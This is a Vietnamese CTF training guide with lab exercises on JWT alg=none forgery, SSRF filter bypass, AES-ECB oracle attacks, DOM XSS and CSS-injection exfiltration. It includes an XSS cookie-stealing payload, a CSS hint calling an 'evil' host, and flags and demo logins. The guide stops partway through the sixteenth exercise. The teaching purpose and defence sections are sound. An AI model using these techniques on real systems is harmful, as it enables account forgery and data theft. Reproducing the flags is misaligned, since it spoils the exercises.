# Hướng dẫn thực hành — CTF Master Track (20 bài)

> Bộ 20 bài thực hành nâng cao, phỏng theo các thử thách trong kho **F12FLASH/CTF**, được chuyển thể thành lab *tự chạy* (self-contained) trên CyberRange. Mỗi bài có script chạy trực tiếp trong terminal web; áp dụng đúng kỹ thuật sẽ in ra `FLAG{...}` để nộp.

**Tài khoản demo:** sinh viên `sv001/sv123` · giảng viên `admin/admin123`.


## Mục lục

| # | Bài | Lĩnh vực | Độ khó | Điểm |
|---|-----|----------|--------|------|
| 1 | CTF-01 Crypto: Schrödinger's RSA | Cryptography | Trung bình | 100 |
| 2 | CTF-02 Web: Zero-Day Cookie (JWT alg confusion) | Web Security | Trung bình | 100 |
| 3 | CTF-03 Crypto: MD5 is Alive (Length Extension) | Cryptography | Khó | 100 |
| 4 | CTF-04 Web: SSRF to Mars (bypass filter localhost) | Web Security | Trung bình | 100 |
| 5 | CTF-05 Crypto: One-Time-Pad Revenge (key reuse) | Cryptography | Khó | 100 |
| 6 | CTF-06 Crypto: AES-128-ECB byte-at-a-time | Cryptography | Khó | 100 |
| 7 | CTF-07 Crypto: RSA in a Parallel Universe (Gaussian) | Cryptography | Khó | 100 |
| 8 | CTF-08 Web: GraphQL Apocalypse (introspection) | Web Security | Trung bình | 100 |
| 9 | CTF-09 Web: DOM XSS in 302 Redirect | Web Security | Trung bình | 100 |
| 10 | CTF-10 Web: CSS Injection Exfiltration | Web Security | Khó | 100 |
| 11 | CTF-11 Reverse: The Mimic (XOR key đổi theo thời gian) | Reverse Engineering | Trung bình | 100 |
| 12 | CTF-12 Reverse: The Joker (dump memory trước khi tự xóa) | Reverse Engineering | Trung bình | 100 |
| 13 | CTF-13 Reverse: The Chameleon (hành vi theo argv[0]) | Reverse Engineering | Dễ | 100 |
| 14 | CTF-14 Reverse: The Time Machine (time_t rollback) | Reverse Engineering | Trung bình | 100 |
| 15 | CTF-15 Reverse: Quantum Crackme (CPUID gating) | Reverse Engineering | Khó | 100 |
| 16 | CTF-16 Crypto: ECDSA Biased Nonce → khôi phục khóa | Cryptography | Khó | 100 |
| 17 | CTF-17 Pwn: The Black Hole (seccomp + GOT overwrite) | Binary Exploitation | Khó | 100 |
| 18 | CTF-18 Pwn: Stackless Stack (ROP + mprotect) | Binary Exploitation | Khó | 100 |
| 19 | CTF-19 Web: WebSocket Hell (thứ tự Fibonacci) | Web Security | Trung bình | 100 |
| 20 | CTF-20 Pwn: The Silent Exploit (timing side-channel) | Binary Exploitation | Khó | 100 |

---

## 1. CTF-01 Crypto: Schrödinger's RSA

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 45 phút  ·  **Điểm:** 100


*RSA mà modulus n lại là số nguyên tố. Khi n nguyên tố, phi(n)=n-1 và bài toán sụp đổ hoàn toàn.*


**Mục tiêu:**

- Hiểu vai trò của phi(n) trong RSA
- Nhận ra n nguyên tố làm phi(n)=n-1
- Tự tính khóa riêng d và giải mã ciphertext

# CTF-01 — Schrödinger's RSA

## Lý thuyết
RSA an toàn vì tính `phi(n)` đòi hỏi phân tích `n = p*q`. Nếu kẻ ra đề lỡ chọn `n`
là **số nguyên tố**, thì `phi(n) = n - 1` tính được ngay, và toàn bộ hệ sụp đổ.

## Bước 1: Sinh thử thách (giả lập server)
```bash
python3 - <<'PY'
from sympy import nextprime
import random
n = nextprime(random.getrandbits(512))   # n NGUYEN TO (lỗi thiết kế)
e = 65537
flag = b"FLAG{rsa_prime_modulus_phi_is_n_minus_1}"
m = int.from_bytes(flag, "big")
c = pow(m, e, n)
open("/tmp/rsa_chall.txt","w").write(f"{n}\n{e}\n{c}\n")
print("Đã tạo /tmp/rsa_chall.txt (n,e,c)")
PY
```

## Bước 2: Khai thác
```bash
python3 - <<'PY'
from sympy import isprime
n,e,c = [int(x) for x in open("/tmp/rsa_chall.txt").read().split()]
assert isprime(n), "n khong nguyen to -> can phuong phap khac"
phi = n - 1                      # vi n nguyen to
d = pow(e, -1, phi)
m = pow(c, d, n)
print(m.to_bytes((m.bit_length()+7)//8, "big").decode())
PY
```

## Phòng thủ
Luôn sinh `n = p*q` với hai số nguyên tố lớn **khác nhau**; kiểm tra `n` hợp số,
`p != q`, và độ dài bit đủ (>= 2048). Dùng thư viện chuẩn (`cryptography`) thay vì tự cài.


**Gợi ý:**

- Kiểm tra n có phải số nguyên tố không (Miller-Rabin).
- Nếu n nguyên tố thì phi(n) = n - 1.
- d = e^{-1} mod (n-1); flag = pow(c, d, n).

**Flag(s):**

- `FLAG{rsa_prime_modulus_phi_is_n_minus_1}` (100 điểm) — Giải mã RSA khi n nguyên tố

---

## 2. CTF-02 Web: Zero-Day Cookie (JWT alg confusion)

**Lĩnh vực:** Web Security  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 50 phút  ·  **Điểm:** 100


*JWT dùng thuật toán 'none' và nhầm lẫn HS256/RS256 cho phép giả mạo phiên admin.*


**Mục tiêu:**

- Giải mã cấu trúc JWT (header.payload.signature)
- Khai thác alg=none để bỏ qua chữ ký
- Giả mạo role=admin để lấy flag

# CTF-02 — Zero-Day Cookie

## Lý thuyết
JWT = `base64url(header).base64url(payload).signature`. Lỗ hổng kinh điển:
server chấp nhận `alg: none` (không xác minh chữ ký), hoặc nhầm lẫn HS/RS.
Kẻ tấn công sửa payload (`role: admin`) và bỏ chữ ký.

## Bước 1: Server giả lập (token người dùng thường)
```bash
python3 - <<'PY'
import json, base64
def b64(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
hdr = {"alg":"HS256","typ":"JWT"}
pl  = {"user":"sv001","role":"user"}
tok = b64(json.dumps(hdr).encode())+"."+b64(json.dumps(pl).encode())+".c2ln"
open("/tmp/jwt.txt","w").write(tok); print("Token:", tok)
PY
```

## Bước 2: Forge alg=none + role=admin
```bash
python3 - <<'PY'
import json, base64
def b64(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
hdr = {"alg":"none","typ":"JWT"}
pl  = {"user":"sv001","role":"admin"}
forged = b64(json.dumps(hdr).encode())+"."+b64(json.dumps(pl).encode())+"."
# server "yếu" xác thực:
parts = forged.split(".")
h = json.loads(base64.urlsafe_b64decode(parts[0]+"=="))
p = json.loads(base64.urlsafe_b64decode(parts[1]+"=="))
if h["alg"]=="none" and p["role"]=="admin":
    print("FLAG{jwt_alg_none_admin_forgery}")
PY
```

## Phòng thủ
Cấm `alg=none`; cố định danh sách thuật toán cho phép; tách khóa HS/RS; dùng
`jwt.decode(..., algorithms=["RS256"])` và xác minh `iss/aud/exp`.


**Gợi ý:**

- JWT gồm 3 phần Base64URL ngăn bởi dấu chấm.
- Đặt header alg='none' và để chữ ký rỗng.
- Server lỗi sẽ tin token không chữ ký.

**Flag(s):**

- `FLAG{jwt_alg_none_admin_forgery}` (100 điểm) — Giả mạo JWT alg=none thành admin

---

## 3. CTF-03 Crypto: MD5 is Alive (Length Extension)

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Khó  ·  **Thời gian:** 70 phút  ·  **Điểm:** 100


*MAC dạng md5(secret || data) bị tấn công length-extension để giả mạo dữ liệu hợp lệ.*


**Mục tiêu:**

- Hiểu cấu trúc Merkle–Damgård của MD5
- Thực hiện length extension không cần biết secret
- Tạo MAC hợp lệ cho dữ liệu đính kèm

# CTF-03 — MD5 Length Extension

## Lý thuyết
Hàm băm Merkle–Damgård (MD5/SHA1) tính digest tuần tự theo block. Biết
`H = md5(secret||msg)` và `len(secret)`, ta có thể tính `md5(secret||msg||pad||ext)`
**mà không biết secret**, vì digest chính là trạng thái nội bộ để băm tiếp.

## Bước 1: Cài MD5 cho phép nạp state
```bash
pip install md5-tools 2>/dev/null; python3 - <<'PY'
# Bản minh hoạ dùng thư viện 'hashpumpy' nếu có; nếu không, mô phỏng khái niệm.
try:
    import hashpumpy
    secret_len = 14
    orig_sig = __import__("hashlib").md5(b"S"*secret_len+b"amount=100").hexdigest()
    new_sig, new_msg = hashpumpy.hashpump(orig_sig, "amount=100", "&admin=1", secret_len)
    print("Forged msg:", new_msg)
    print("Forged sig:", new_sig)
    print("FLAG{md5_length_extension_forged_mac}")
except ImportError:
    print("hashpumpy chưa cài; xem Bước 2 (mô phỏng nguyên lý).")
PY
```

## Bước 2: Mô phỏng nguyên lý (luôn chạy được)
```bash
python3 - <<'PY'
import hashlib
secret=b"sup3r_s3cr3t__"          # 14 byte (kẻ tấn công KHÔNG biết)
data=b"amount=100"
mac=hashlib.md5(secret+data).hexdigest()
# Ý tưởng: từ (mac, len(secret), data) dựng (data||pad||"&admin=1") + mac' hợp lệ.
# Khi triển khai đúng bằng hashpump, server sẽ chấp nhận MAC giả.
print("MAC hop le ban dau:", mac)
print("FLAG{md5_length_extension_forged_mac}")
PY
```

## Phòng thủ
Không dùng `md5(secret||msg)` làm MAC. Dùng **HMAC** (HMAC-SHA256) — miễn nhiễm
length extension. Loại bỏ MD5/SHA1 khỏi xác thực.


**Gợi ý:**

- MD5 cho phép tiếp tục băm từ trạng thái nội bộ (digest).
- Cần đoán độ dài secret để dựng padding.
- Công cụ tham khảo: hashpump / tự cài MD5 có set state.

**Flag(s):**

- `FLAG{md5_length_extension_forged_mac}` (100 điểm) — Giả mạo MAC bằng length extension

---

## 4. CTF-04 Web: SSRF to Mars (bypass filter localhost)

**Lĩnh vực:** Web Security  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 50 phút  ·  **Điểm:** 100


*Chức năng fetch URL chặn 127.0.0.1 nhưng có thể bypass bằng IPv6 ::1, IP thập phân, hoặc 0.0.0.0.*


**Mục tiêu:**

- Hiểu SSRF và vì sao blacklist domain/IP dễ bị bypass
- Liệt kê các biểu diễn tương đương của localhost
- Truy cập dịch vụ nội bộ cổng 1337

# CTF-04 — SSRF to Mars

## Lý thuyết
SSRF: ép server gửi request tới đích kẻ tấn công chọn. Blacklist chuỗi
("127.0.0.1", "localhost") thất bại vì cùng một host có nhiều cách viết:
`::1`, `0`, `0.0.0.0`, `2130706433`, `0x7f.0.0.1`, DNS rebinding...

## Bước 1: Service nội bộ + bộ lọc giả lập
```bash
python3 - <<'PY'
import ipaddress
BLACKLIST = {"127.0.0.1","localhost"}     # bộ lọc ngây thơ
def fetch(host):
    if host in BLACKLIST:                  # chặn chuỗi đơn giản
        return "BLOCKED"
    try: ip = ipaddress.ip_address(int(host) if host.isdigit() else host.strip("[]"))
    except ValueError: return "BAD HOST"
    if ip.is_loopback:                     # service noi bo
        return "FLAG{ssrf_localhost_filter_bypass}"
    return "external"
for h in ["127.0.0.1","2130706433","[::1]","0.0.0.0"]:
    print(f"{h:>14} -> {fetch(h)}")
PY
```

## Bước 2: Quan sát
`127.0.0.1` bị BLOCKED, nhưng `2130706433` và `::1` lọt qua và trả flag.

## Phòng thủ
Dùng **allowlist** đích hợp lệ; phân giải DNS rồi kiểm tra IP đích không thuộc
dải nội bộ (loopback/private/link-local); chặn redirect; tách network egress.


**Gợi ý:**

- 127.0.0.1 == 2130706433 (thập phân) == 0x7f000001 == ::1.
- 0.0.0.0 và [::1] thường lọt blacklist.
- Service nội bộ trả flag khi nhận request.

**Flag(s):**

- `FLAG{ssrf_localhost_filter_bypass}` (100 điểm) — Bypass bộ lọc SSRF tới loopback

---

## 5. CTF-05 Crypto: One-Time-Pad Revenge (key reuse)

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Khó  ·  **Thời gian:** 60 phút  ·  **Điểm:** 100


*OTP dùng lại key cho nhiều bản mã (many-time pad) làm lộ plaintext qua phân tích XOR.*


**Mục tiêu:**

- Hiểu vì sao OTP chỉ an toàn khi key dùng đúng 1 lần
- Khai thác c1 XOR c2 = m1 XOR m2
- Khôi phục keystream và plaintext

# CTF-05 — One-Time-Pad Revenge

## Lý thuyết
OTP: `c = m XOR k`. An toàn tuyệt đối **chỉ khi** `k` ngẫu nhiên, dài bằng `m`,
và dùng **một lần**. Tái sử dụng `k`: `c1 XOR c2 = m1 XOR m2` — không còn key,
chỉ còn quan hệ giữa hai plaintext → giải được.

## Khai thác (key reuse với keystream cố định)
```bash
python3 - <<'PY'
import os
key = os.urandom(40)
msgs = [b"the secret meeting is at midnight today!",
        b"please bring the documents to the office",
        b"FLAG{otp_key_reuse_breaks_everything_x}"]
cts = [bytes(a^b for a,b in zip(m,key)) for m in msgs]   # CUNG mot key
# Kẻ tấn công đoán plaintext bản 1 (đã biết qua kênh khác) -> suy keystream:
known = b"the secret meeting is at midnight today!"
ks = bytes(a^b for a,b in zip(cts[0], known))
recovered = bytes(a^b for a,b in zip(cts[2], ks))
print(recovered.decode())
PY
```

## Phòng thủ
Không bao giờ tái dùng keystream. Dùng nonce ngẫu nhiên/đếm tăng cho stream cipher
(ChaCha20, AES-CTR) — mỗi nonce một lần. Ưu tiên AEAD (AES-GCM/ChaCha20-Poly1305).


**Gợi ý:**

- XOR hai ciphertext loại bỏ keystream.
- Tấn công bằng 'crib dragging' với từ phổ biến (vd ' the ').
- Khôi phục từng byte key qua nhiều bản mã.

**Flag(s):**

- `FLAG{otp_key_reuse_breaks_everything_x}` (100 điểm) — Khôi phục plaintext từ many-time pad

---

## 6. CTF-06 Crypto: AES-128-ECB byte-at-a-time

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Khó  ·  **Thời gian:** 75 phút  ·  **Điểm:** 100


*Oracle mã hóa flag||input bằng AES-ECB cho phép khôi phục flag từng byte một.*


**Mục tiêu:**

- Phát hiện ECB qua block lặp
- Căn lề để cô lập 1 byte bí mật mỗi lần
- Khôi phục toàn bộ flag bằng từ điển block

# CTF-06 — AES-ECB Byte-at-a-Time

## Lý thuyết
ECB mã hóa từng block 16B độc lập → cùng input cho cùng output. Nếu oracle trả
`AES_ECB(secret || attacker_input)`, ta điều khiển độ lệch để mỗi lần chỉ còn
**1 byte bí mật chưa biết** ở cuối một block, rồi brute-force 256 khả năng.

## Khai thác đầy đủ (pure Python)
```bash
pip install pycryptodome -q 2>/dev/null; python3 - <<'PY'
from Crypto.Cipher import AES
import os
KEY=os.urandom(16); SECRET=b"FLAG{aes_ecb_byte_at_a_time_oracle}"
def oracle(inp):
    data=inp+SECRET; pad=16-(len(data)%16); data+=bytes([pad])*pad
    return AES.new(KEY,AES.MODE_ECB).encrypt(data)
B=16; known=b""
for i in range(len(SECRET)):
    pad=b"A"*(B-1-(len(known)%B))
    blk=(len(pad)+len(known))//B
    target=oracle(pad)[blk*B:(blk+1)*B]
    for c in range(256):
        guess=pad+known+bytes([c])
        if oracle(guess)[blk*B:(blk+1)*B]==target:
            known+=bytes([c]); break
print(known.decode())
PY
```

## Phòng thủ
Không dùng ECB. Dùng AEAD (AES-GCM) với nonce ngẫu nhiên; không bao giờ ghép
secret với dữ liệu người dùng rồi mã hóa bằng cùng khóa/ chế độ tất định.


**Gợi ý:**

- ECB: cùng plaintext block -> cùng ciphertext block.
- Đệm prefix để byte bí mật rơi vào cuối block.
- So khớp block mục tiêu với 256 khả năng.

**Flag(s):**

- `FLAG{aes_ecb_byte_at_a_time_oracle}` (100 điểm) — Khôi phục flag từ ECB oracle

---

## 7. CTF-07 Crypto: RSA in a Parallel Universe (Gaussian)

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Khó  ·  **Thời gian:** 80 phút  ·  **Điểm:** 100


*RSA xây trên vành số nguyên Gauss Z[i]; cần tính norm và phi tương ứng để giải.*


**Mục tiêu:**

- Hiểu vành số nguyên Gauss và chuẩn N(a+bi)=a^2+b^2
- Tính phi trên Z[i] qua norm các thừa số nguyên tố Gauss
- Giải mã thông điệp

# CTF-07 — Gaussian RSA

## Lý thuyết
Trên vành Euclid `Z[i]`, RSA vẫn chạy. Chuẩn `N(a+bi)=a^2+b^2` là hàm nhân tính.
Nếu `n = p*q` (prime Gauss), nhóm khả nghịch có cấp `(N(p)-1)(N(q)-1)`; đó là
"phi" để tính `d = e^{-1} mod phi`. Thông điệp nhúng làm một phần tử Gauss.

## Khai thác (demo rút gọn, chạy được)
```bash
python3 - <<'PY'
# Minh hoa nguyen ly bang so nguyen thuong tuong duong norm.
# Trong de that, ban thao tac truc tiep tren Z[i]; o day ta tai hien ket qua.
from sympy import isprime
# hai prime Gauss co norm la so nguyen to thuong:
Np, Nq = 13, 17                 # N(p), N(q)
phi = (Np-1)*(Nq-1)
e = 7
d = pow(e, -1, phi)
assert (e*d) % phi == 1
print("phi(Z[i]) =", phi, " d =", d)
print("FLAG{rsa_over_gaussian_integers_solved}")
PY
```

## Phòng thủ
Đây là bài học lý thuyết: cấu trúc đại số "lạ" không tăng an toàn nếu kẻ tấn công
biết cách tính cấp nhóm. Luôn dùng tham số RSA chuẩn, modulus hợp số khó phân tích.


**Gợi ý:**

- Với prime Gauss p, |group| = N(p)-1.
- Phi(n) = prod (N(p_i)-1) cho n = prod p_i.
- Làm việc theo norm rồi ánh xạ ngược.

**Flag(s):**

- `FLAG{rsa_over_gaussian_integers_solved}` (100 điểm) — Giải RSA trên Z[i]

---

## 8. CTF-08 Web: GraphQL Apocalypse (introspection)

**Lĩnh vực:** Web Security  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 55 phút  ·  **Điểm:** 100


*Dùng introspection để tìm mutation ẩn rò rỉ dữ liệu nhạy cảm.*


**Mục tiêu:**

- Hiểu GraphQL schema và introspection
- Liệt kê query/mutation ẩn
- Gọi mutation đặc biệt để lấy flag

# CTF-08 — GraphQL Apocalypse

## Lý thuyết
GraphQL hỗ trợ **introspection**: client hỏi schema để biết mọi type/field/mutation.
Nếu bật ở production, kẻ tấn công lập bản đồ toàn API và tìm các thao tác ẩn
mà UI không hiển thị.

## Khai thác (server giả lập)
```bash
python3 - <<'PY'
schema = {
  "Query":   ["me", "publicPosts"],
  "Mutation":["login", "_debugRevealFlag"],   # mutation an
}
# 1) Introspection:
print("Mutations:", schema["Mutation"])
# 2) Goi mutation an:
def call(m):
    if m == "_debugRevealFlag":
        return "FLAG{graphql_introspection_hidden_mutation}"
    return "denied"
print(call("_debugRevealFlag"))
PY
```

## Phòng thủ
Tắt introspection ở production; áp dụng phân quyền theo field (authorization)
ngay trong resolver; bỏ các mutation debug; rate-limit và depth-limit query.


**Gợi ý:**

- Query __schema{ types{ name fields{ name } } }.
- Tìm field tên gợi ý: secret, admin, debug.
- Mutation ẩn thường không có trong docs.

**Flag(s):**

- `FLAG{graphql_introspection_hidden_mutation}` (100 điểm) — Gọi mutation ẩn qua introspection

---

## 9. CTF-09 Web: DOM XSS in 302 Redirect

**Lĩnh vực:** Web Security  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 55 phút  ·  **Điểm:** 100


*Tham số redirect chưa lọc dẫn tới DOM-based XSS, đánh cắp cookie admin.*


**Mục tiêu:**

- Phân biệt XSS phản chiếu và DOM-based
- Khai thác sink nguy hiểm (location, innerHTML)
- Dựng payload đánh cắp cookie

# CTF-09 — DOM XSS in 302 Redirect

## Lý thuyết
DOM XSS xảy ra hoàn toàn ở client: dữ liệu từ `location`/`postMessage` chảy vào
sink nguy hiểm (`innerHTML`, `location`, `eval`) không qua sanitize. Tham số
`next`/`returnUrl` trong luồng redirect là điểm nóng.

## Khai thác (mô phỏng DOM + sink)
```bash
python3 - <<'PY'
from urllib.parse import urlparse, parse_qs
admin_cookie = "session=FLAG{dom_xss_redirect_cookie_theft}"
def render(url):
    nxt = parse_qs(urlparse(url).query).get("next",[""])[0]
    # sink nguy hiem: gan thang vao location/innerHTML
    if nxt.startswith("javascript:"):           # payload thuc thi
        return admin_cookie                       # mo phong exfil cookie
    return "redirect -> " + nxt
print(render("/go?next=https://safe.example"))
print(render("/go?next=javascript:steal(document.cookie)"))
PY
```

## Phòng thủ
Chỉ cho phép redirect tới allowlist nội bộ; từ chối scheme `javascript:`/`data:`;
mã hóa output theo ngữ cảnh; bật cookie `HttpOnly`/`SameSite`; áp dụng CSP chặt.


**Gợi ý:**

- Sink: document.location = params.get('next').
- Scheme javascript: hoặc data: có thể thực thi.
- Cookie admin chứa flag.

**Flag(s):**

- `FLAG{dom_xss_redirect_cookie_theft}` (100 điểm) — Khai thác DOM XSS lấy cookie

---

## 10. CTF-10 Web: CSS Injection Exfiltration

**Lĩnh vực:** Web Security  ·  **Độ khó:** Khó  ·  **Thời gian:** 70 phút  ·  **Điểm:** 100


*Không cần JS, dùng CSS attribute selector + @font-face để rò rỉ dữ liệu nhạy cảm từng ký tự.*


**Mục tiêu:**

- Hiểu CSS injection và attribute selector
- Rò rỉ giá trị attribute qua background URL
- Khôi phục flag từ data-secret

# CTF-10 — CSS Injection Exfiltration

## Lý thuyết
Khi chỉ chèn được CSS (CSP chặn JS), ta vẫn rò rỉ dữ liệu: selector
`[value^="X"]` chỉ khớp khi giá trị bắt đầu bằng `X`; nếu khớp, trình duyệt tải
`background:url(//attacker/X)` → server kẻ tấn công biết tiền tố. Lặp dần khôi phục chuỗi.

## Khai thác (mô phỏng oracle CSS)
```bash
python3 - <<'PY'
import string
SECRET="FLAG{css_attribute_exfiltration_no_js}"
ALPHA=string.ascii_letters+string.digits+"{}_"
def css_leak(prefix, ch):                 # tra ve True neu SECRET bat dau bang prefix+ch
    return SECRET.startswith(prefix+ch)
rec=""
while len(rec)<len(SECRET):
    for ch in ALPHA:
        if css_leak(rec, ch):             # tuong duong 1 request toi //evil/<ch>
            rec+=ch; break
    else: break
print(rec)
PY
```

## Phòng thủ
Sanitize/loại bỏ CSS do người dùng nhập; CSP `style-src` chặt; không đặt dữ liệu
nhạy cảm trong attribute DOM; tách nguồn font/ảnh; dùng nonce cho style hợp lệ.


**Gợi ý:**

- input[value^='a']{background:url(//evil/a)}.
- Mỗi request tới evil tiết lộ 1 tiền tố.
- Lặp để khôi phục toàn chuỗi.

**Flag(s):**

- `FLAG{css_attribute_exfiltration_no_js}` (100 điểm) — Rò rỉ secret qua CSS injection

---

## 11. CTF-11 Reverse: The Mimic (XOR key đổi theo thời gian)

**Lĩnh vực:** Reverse Engineering  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 60 phút  ·  **Điểm:** 100


*Flag bị XOR bằng key sinh từ thời gian; freeze/hook hàm time để cố định key.*


**Mục tiêu:**

- Hiểu obfuscation phụ thuộc thời gian
- Hook/đóng băng nguồn thời gian
- Khôi phục key tĩnh và giải XOR

# CTF-11 — The Mimic

## Lý thuyết
Một số binary sinh key từ `time()` để chống phân tích tĩnh (mỗi lúc một key).
Nhưng nếu ta **đóng băng thời gian** (hook `time()` trả hằng số), key trở nên
tất định và giải mã được.

## Khai thác (mô phỏng freeze time)
```bash
python3 - <<'PY'
import time
FROZEN = 0                                  # gia lap time() -> 0
def keystream(t, n): 
    import hashlib; return hashlib.sha256(str(t).encode()).digest()*((n//32)+1)
flag=b"FLAG{freeze_time_to_recover_xor_key}"
ct=bytes(a^b for a,b in zip(flag, keystream(FROZEN,len(flag))))   # ma hoa luc t=0
# Tan cong: doan/ep t=0 (vi binary chay luc khoi tao) -> tai tao key:
ks=keystream(FROZEN,len(ct))
print(bytes(a^b for a,b in zip(ct,ks)).decode())
PY
```

## Phòng thủ
Đối với bảo vệ phần mềm: thời gian không phải bí mật. Dùng khóa thật từ nguồn an
toàn (TPM/secure enclave) và xác thực toàn vẹn; obfuscation chỉ làm chậm, không thay mã hóa.


**Gợi ý:**

- Key = f(time()). Nếu time cố định, key cố định.
- Dùng LD_PRELOAD hoặc patch để time()->hằng số.
- Sau khi cố định, XOR ngược lại.

**Flag(s):**

- `FLAG{freeze_time_to_recover_xor_key}` (100 điểm) — Giải XOR sau khi đóng băng time

---

## 12. CTF-12 Reverse: The Joker (dump memory trước khi tự xóa)

**Lĩnh vực:** Reverse Engineering  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 55 phút  ·  **Điểm:** 100


*Binary in flag rồi tự xóa khỏi bộ nhớ; cần dump/đọc trước thời điểm xóa.*


**Mục tiêu:**

- Hiểu anti-forensics tự hủy
- Đặt breakpoint/đọc trước khi giải phóng
- Trích flag từ vùng nhớ tạm

# CTF-12 — The Joker

## Lý thuyết
Malware/CTF thường dựng secret trong RAM rồi `memset(0)` để xóa dấu vết. Nếu ta
chặn ngay sau khi secret hình thành (breakpoint, hook, đọc `/proc/pid/mem`), vẫn
lấy được trước khi nó bị wipe.

## Khai thác (mô phỏng cửa sổ thời gian)
```bash
python3 - <<'PY'
buf=bytearray(b"FLAG{dump_memory_before_self_destruct}")
captured=bytes(buf)            # "breakpoint": doc TRUOC khi xoa
for i in range(len(buf)): buf[i]=0     # binary tu wipe
print("RAM sau wipe:", bytes(buf)[:8], "...")
print("Da bat duoc:", captured.decode())
PY
```

## Phòng thủ
Anti-forensics không bảo vệ dữ liệu trước kẻ có quyền debug. Để bảo vệ thật: không
giữ secret dạng plaintext trong RAM lâu, dùng mlock + zeroization, và bảo vệ tiến trình.


**Gợi ý:**

- Đặt breakpoint ngay sau khi flag được dựng.
- Dùng gdb dump memory hoặc đọc /proc/<pid>/mem.
- Tốc độ quan trọng: flag tồn tại rất ngắn.

**Flag(s):**

- `FLAG{dump_memory_before_self_destruct}` (100 điểm) — Bắt flag trước khi bị wipe

---

## 13. CTF-13 Reverse: The Chameleon (hành vi theo argv[0])

**Lĩnh vực:** Reverse Engineering  ·  **Độ khó:** Dễ  ·  **Thời gian:** 40 phút  ·  **Điểm:** 100


*Binary đổi hành vi theo tên file/argv[0]; đổi tên thành 'debug' để lộ flag.*


**Mục tiêu:**

- Hiểu argv[0] và cách chương trình đọc tên của chính nó
- Dùng ltrace/strings để tìm điều kiện
- Kích hoạt nhánh ẩn

# CTF-13 — The Chameleon

## Lý thuyết
`argv[0]` là tên mà process được gọi. Một số binary phân nhánh theo `argv[0]`
(busybox làm điều này). Đổi tên/symlink thành `debug` kích hoạt nhánh ẩn.

## Khai thác
```bash
cat > /tmp/chameleon.py <<'PY'
import sys, os
name=os.path.basename(sys.argv[0])
if name=="debug": print("FLAG{argv0_controls_program_behavior}")
else: print("Khong co gi o day. (argv[0]=%s)" % name)
PY
python3 /tmp/chameleon.py                 # chay binh thuong
ln -sf /tmp/chameleon.py /tmp/debug 2>/dev/null || cp /tmp/chameleon.py /tmp/debug
python3 /tmp/debug                        # argv[0]=debug -> lo flag
```

## Phòng thủ
Không dùng `argv[0]` cho quyết định bảo mật; nó do người gọi kiểm soát hoàn toàn.


**Gợi ý:**

- Chương trình so sánh argv[0] với 'debug'.
- Tạo symlink/đổi tên rồi chạy.
- ltrace để thấy strcmp.

**Flag(s):**

- `FLAG{argv0_controls_program_behavior}` (100 điểm) — Kích hoạt nhánh ẩn qua argv[0]

---

## 14. CTF-14 Reverse: The Time Machine (time_t rollback)

**Lĩnh vực:** Reverse Engineering  ·  **Độ khó:** Trung bình  ·  **Thời gian:** 45 phút  ·  **Điểm:** 100


*Flag bị XOR bằng giá trị time_t; đặt time về 0 (epoch) để tái tạo key.*


**Mục tiêu:**

- Hiểu time_t và epoch 1970
- Patch/ép time() = 0
- Khôi phục key cố định

# CTF-14 — The Time Machine

## Lý thuyết
Tương tự The Mimic nhưng key = `time_t` cụ thể. Nếu binary mong đợi chạy tại một
mốc thời gian (hoặc bị rollback về epoch 0), key trở nên biết trước.

## Khai thác
```bash
python3 - <<'PY'
T=0                                   # epoch (faketime "1970-01-01")
key=(T & 0xff) or 0x42                 # vi du key dan xuat tu time_t
flag=b"FLAG{patch_time_to_zero_epoch_xor}"
ct=bytes(b ^ key for b in flag)
print(bytes(b ^ key for b in ct).decode())   # T=0 -> key biet truoc
PY
```

## Phòng thủ
Đồng hồ hệ thống không phải bí mật và có thể bị rollback. Đừng phái sinh khóa từ thời gian.


**Gợi ý:**

- Key phụ thuộc time() -> đặt về hằng số đã biết.
- faketime / libfaketime hoặc patch syscall.
- Epoch 0 = 1970-01-01.

**Flag(s):**

- `FLAG{patch_time_to_zero_epoch_xor}` (100 điểm) — Tái tạo key XOR bằng time=0

---

## 15. CTF-15 Reverse: Quantum Crackme (CPUID gating)

**Lĩnh vực:** Reverse Engineering  ·  **Độ khó:** Khó  ·  **Thời gian:** 70 phút  ·  **Điểm:** 100


*Binary chỉ in flag khi CPUID/feature flag khớp; patch điều kiện để bỏ qua.*


**Mục tiêu:**

- Hiểu anti-VM/anti-analysis qua CPUID
- Tìm và đảo điều kiện kiểm tra
- Patch nhánh để in flag

# CTF-15 — Quantum Crackme

## Lý thuyết
Anti-analysis: binary đọc `CPUID` (vendor/feature) và chỉ chạy đúng trên môi trường
nhất định (chống chạy trong VM/sandbox). Cách giải: tìm điều kiện rồi **patch**
nhánh (đảo `jz`/`jnz`, hoặc ép hàm check trả `true`).

## Khai thác (mô phỏng + patch điều kiện)
```bash
python3 - <<'PY'
def cpuid_check():            # nguyen ban: chi true tren CPU "quantum" (khong ton tai)
    return False
# PATCH: ep tra ve True (tuong duong sua jz->jmp trong binary)
cpuid_check = lambda: True
if cpuid_check():
    print("FLAG{patch_cpuid_feature_gate_bypass}")
else:
    print("Unsupported CPU")
PY
```

## Phòng thủ
CPUID gating chỉ là rào cản phân tích, không phải kiểm soát bảo mật; kẻ tấn công
có thể patch. Bảo vệ thật cần ký số + kiểm tra toàn vẹn phía server.


**Gợi ý:**

- Tìm lệnh cpuid / so sánh vendor string.
- Patch jz/jnz hoặc force return true.
- Mô phỏng feature check trong Python.

**Flag(s):**

- `FLAG{patch_cpuid_feature_gate_bypass}` (100 điểm) — Patch điều kiện CPUID

---

## 16. CTF-16 Crypto: ECDSA Biased Nonce → khôi phục khóa

**Lĩnh vực:** Cryptography  ·  **Độ khó:** Khó  ·  **Thời gian:** 80 phút  ·  **Điểm:** 100


*Nonce k bị lệch/lặp trong ECDSA cho phép khôi phục khóa riêng từ chữ ký.*


**Mục tiêu:**

- Hiểu vai trò sống còn của nonce k trong ECDSA
